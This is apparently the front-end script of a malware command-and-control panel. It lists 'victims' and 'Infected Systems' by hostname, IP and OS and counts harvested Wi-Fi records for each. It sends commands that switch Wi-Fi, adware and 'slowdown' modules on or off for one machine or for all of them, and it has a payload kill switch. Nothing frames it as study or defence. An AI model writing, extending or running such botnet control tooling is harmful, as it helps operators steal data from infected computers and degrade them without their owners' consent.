// app.js - Cyberpunk dashboard interactions

const toastEl = document.getElementById('toast');

function showToast(message, type = 'success', duration = 3000) {
  if (!toastEl) return;
  toastEl.textContent = message;
  toastEl.className = `toast show ${type}`;
  clearTimeout(showToast._timer);
  showToast._timer = setTimeout(() => {
    toastEl.className = 'toast';
  }, duration);
}

function setActiveTab(tabName) {
  document.querySelectorAll('.tab').forEach(t => {
    t.classList.toggle('active', t.dataset.tab === tabName);
  });
  document.querySelectorAll('.panel').forEach(p => {
    p.classList.toggle('active', p.id === `panel-${tabName}`);
  });
}

function initTabs() {
  document.querySelectorAll('.tab').forEach(tab => {
    tab.addEventListener('click', () => setActiveTab(tab.dataset.tab));
  });
}

function filterVictims() {
  const query = (document.getElementById('search')?.value || '').toLowerCase();
  document.querySelectorAll('#victims-list .card[data-host]').forEach(card => {
    const host = card.dataset.host.toLowerCase();
    const ip = card.dataset.ip.toLowerCase();
    const match = !query || host.includes(query) || ip.includes(query);
    card.style.display = match ? '' : 'none';
  });
}

function postCommand(body) {
  return fetch('/command', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams(body).toString()
  }).then(r => r.json());
}

function globalCommand(action) {
  const confirmText = action === 'activate-all'
    ? 'Activate ALL payloads on all victims?'
    : action === 'kill-all'
      ? 'Kill ALL payloads on all victims?'
      : 'Toggle the kill-switch?';

  if (!confirm(confirmText)) return;

  const payload = { victim_id: 'all', module: 'all' };
  if (action === 'activate-all') payload.action = 'start';
  if (action === 'kill-all') payload.action = 'stop';
  if (action === 'toggle-kill') payload.action = 'toggle';

  postCommand(payload)
    .then(res => showToast(res.status || res.error || 'Command sent', res.error ? 'error' : 'success'))
    .catch(err => showToast(err.message || 'Network error', 'error'));
}

function attachActionHandlers() {
  // Global action buttons (Dashboard/Controls)
  document.querySelectorAll('[data-action]').forEach(btn => {
    if (btn._hasHandler) return;
    btn.addEventListener('click', () => globalCommand(btn.dataset.action));
    btn._hasHandler = true;
  });

  // Victim details buttons
  document.querySelectorAll('[data-details]').forEach(btn => {
    if (btn._hasHandler) return;
    btn.addEventListener('click', () => {
      const victimId = btn.dataset.details;
      showToast(`Details view for ${victimId} not implemented yet`, 'error');
    });
    btn._hasHandler = true;
  });

  // Individual module command buttons
  document.querySelectorAll('[data-cmd-victim]').forEach(btn => {
    if (btn._hasHandler) return;
    btn.addEventListener('click', () => {
      const victimId = btn.dataset.cmdVictim;
      const module = btn.dataset.cmdModule;
      const action = btn.dataset.cmdAction;
      
      postCommand({ victim_id: victimId, module: module, action: action })
        .then(res => showToast(`${module.toUpperCase()} ${action.toUpperCase()} queued for ${victimId}`, 'success'))
        .catch(err => showToast(err.message || 'Network error', 'error'));
    });
    btn._hasHandler = true;
  });

  const search = document.getElementById('search');
  if (search && !search._hasHandler) {
    search.addEventListener('input', filterVictims);
    search._hasHandler = true;
  }
}

function init() {
  initTabs();
  attachActionHandlers();

  // Start periodic polling to update the dashboard UI
  setInterval(refreshDashboard, 5000);
}

function refreshDashboard() {
  // Only refresh if the active panel is 'dashboard', 'victims', or 'commands'
  const activeTab = document.querySelector('.tab.active')?.dataset.tab;
  if (['dashboard', 'victims', 'commands'].includes(activeTab)) {
    fetchVictims();
    fetchCheckins();
  }
}

async function fetchVictims() {
  try {
    const res = await fetch('/api/victims');
    const data = await res.json();
    updateVictimsUI(data.victims);
  } catch (err) {
    console.error('Failed to fetch victims:', err);
  }
}

async function fetchCheckins() {
  try {
    const res = await fetch('/api/checkins');
    const data = await res.json();
    updateCommandsUI(data.checkins);
  } catch (err) {
    console.error('Failed to fetch checkins:', err);
  }
}

function updateVictimsUI(victims) {
  const list = document.getElementById('victims-list');
  if (!list) return;

  // Update Infected Systems badge count
  document.querySelectorAll('.badge').forEach(badge => {
    if (badge.previousElementSibling?.textContent.includes('Infected Systems')) {
      badge.textContent = victims.length;
    }
  });

  // If the list is empty, show a message
  if (victims.length === 0) {
    list.innerHTML = '<p class="text-muted" style="text-align: center; margin-top: 2rem;">No systems connected yet...</p>';
    return;
  }

  // Check if we need to rebuild the list (if count changed or list is currently empty/placeholder)
  const currentCards = list.querySelectorAll('.card');
  const needsFullRebuild = currentCards.length !== victims.length || list.querySelector('p.text-muted');

  if (needsFullRebuild) {
    let html = '';
    victims.forEach(v => {
      const wifiCount = Array.isArray(v.wifi_data) ? v.wifi_data.length : 0;
      const statusClass = v.status === 'active' ? 'status-active' : 'status-inactive';
      
      html += `
        <div class="card" data-host="${v.hostname}" data-ip="${v.ip}" data-victim-id="${v.victim_id}">
          <div class="panel-title">
            <div>
              <strong>${v.hostname}</strong>
              <span class="${statusClass}">(${v.status})</span>
            </div>
            <span class="text-muted">${v.last_seen}</span>
          </div>
          <div style="display: grid; grid-template-columns: repeat(auto-fit,minmax(150px,1fr)); gap: 0.85rem; margin-top: 1rem;">
            <div><strong>ID:</strong> ${v.victim_id}</div>
            <div><strong>IP:</strong> ${v.ip}</div>
            <div><strong>OS:</strong> ${v.os || 'Unknown'}</div>
            <div><strong>WiFi:</strong> ${wifiCount}</div>
          </div>
          <div class="flex flex-wrap gap-2" style="margin-top: 1rem;">
            <div class="module-controls">
              <span class="module-label">WiFi:</span>
              <button class="btn-sm btn-green" data-cmd-victim="${v.victim_id}" data-cmd-module="wifi" data-cmd-action="start">ON</button>
              <button class="btn-sm btn-red" data-cmd-victim="${v.victim_id}" data-cmd-module="wifi" data-cmd-action="stop">OFF</button>
            </div>
            <div class="module-controls">
              <span class="module-label">Adware:</span>
              <button class="btn-sm btn-green" data-cmd-victim="${v.victim_id}" data-cmd-module="adware" data-cmd-action="start">ON</button>
              <button class="btn-sm btn-red" data-cmd-victim="${v.victim_id}" data-cmd-module="adware" data-cmd-action="stop">OFF</button>
            </div>
            <div class="module-controls">
              <span class="module-label">Slowdown:</span>
              <button class="btn-sm btn-green" data-cmd-victim="${v.victim_id}" data-cmd-module="slowdown" data-cmd-action="start">ON</button>
              <button class="btn-sm btn-red" data-cmd-victim="${v.victim_id}" data-cmd-module="slowdown" data-cmd-action="stop">OFF</button>
            </div>
          </div>
          <div class="flex flex-wrap gap-2" style="margin-top: 0.5rem; border-top: 1px solid rgba(255,255,255,0.1); padding-top: 0.5rem;">
            <button class="btn btn-green" data-cmd-victim="${v.victim_id}" data-cmd-module="all" data-cmd-action="start">ALL ON</button>
            <button class="btn btn-red" data-cmd-victim="${v.victim_id}" data-cmd-module="all" data-cmd-action="stop">ALL OFF</button>
            <button class="btn btn-gray" data-details="${v.victim_id}">Details</button>
          </div>
        </div>
      `;
    });
    list.innerHTML = html;
    attachActionHandlers();
  } else {
    // Just update existing cards to avoid UI flicker
    victims.forEach(v => {
      const card = list.querySelector(`[data-victim-id="${v.victim_id}"]`);
      if (card) {
        const statusSpan = card.querySelector('span[class^="status-"]');
        if (statusSpan) {
          statusSpan.className = v.status === 'active' ? 'status-active' : 'status-inactive';
          statusSpan.textContent = `(${v.status})`;
        }
        const lastSeenSpan = card.querySelector('.text-muted');
        if (lastSeenSpan) lastSeenSpan.textContent = v.last_seen;
      }
    });
  }
}

function updateCommandsUI(checkins) {
  const commandLog = document.querySelector('#panel-commands .output-box');
  if (!commandLog) return;

  // Update recent commands count badge
  document.querySelectorAll('.badge').forEach(badge => {
    if (badge.previousElementSibling?.textContent.includes('Recent Commands')) {
      badge.textContent = checkins.length;
    }
  });

  // We could prepend new log items here if they aren't already present
  // For now, let's just log to console to verify polling works
  console.log(`Dashboard refreshed: ${checkins.length} checkins found.`);
}

if (document.readyState === 'loading') {
  document.addEventListener('DOMContentLoaded', init);
} else {
  init();
}
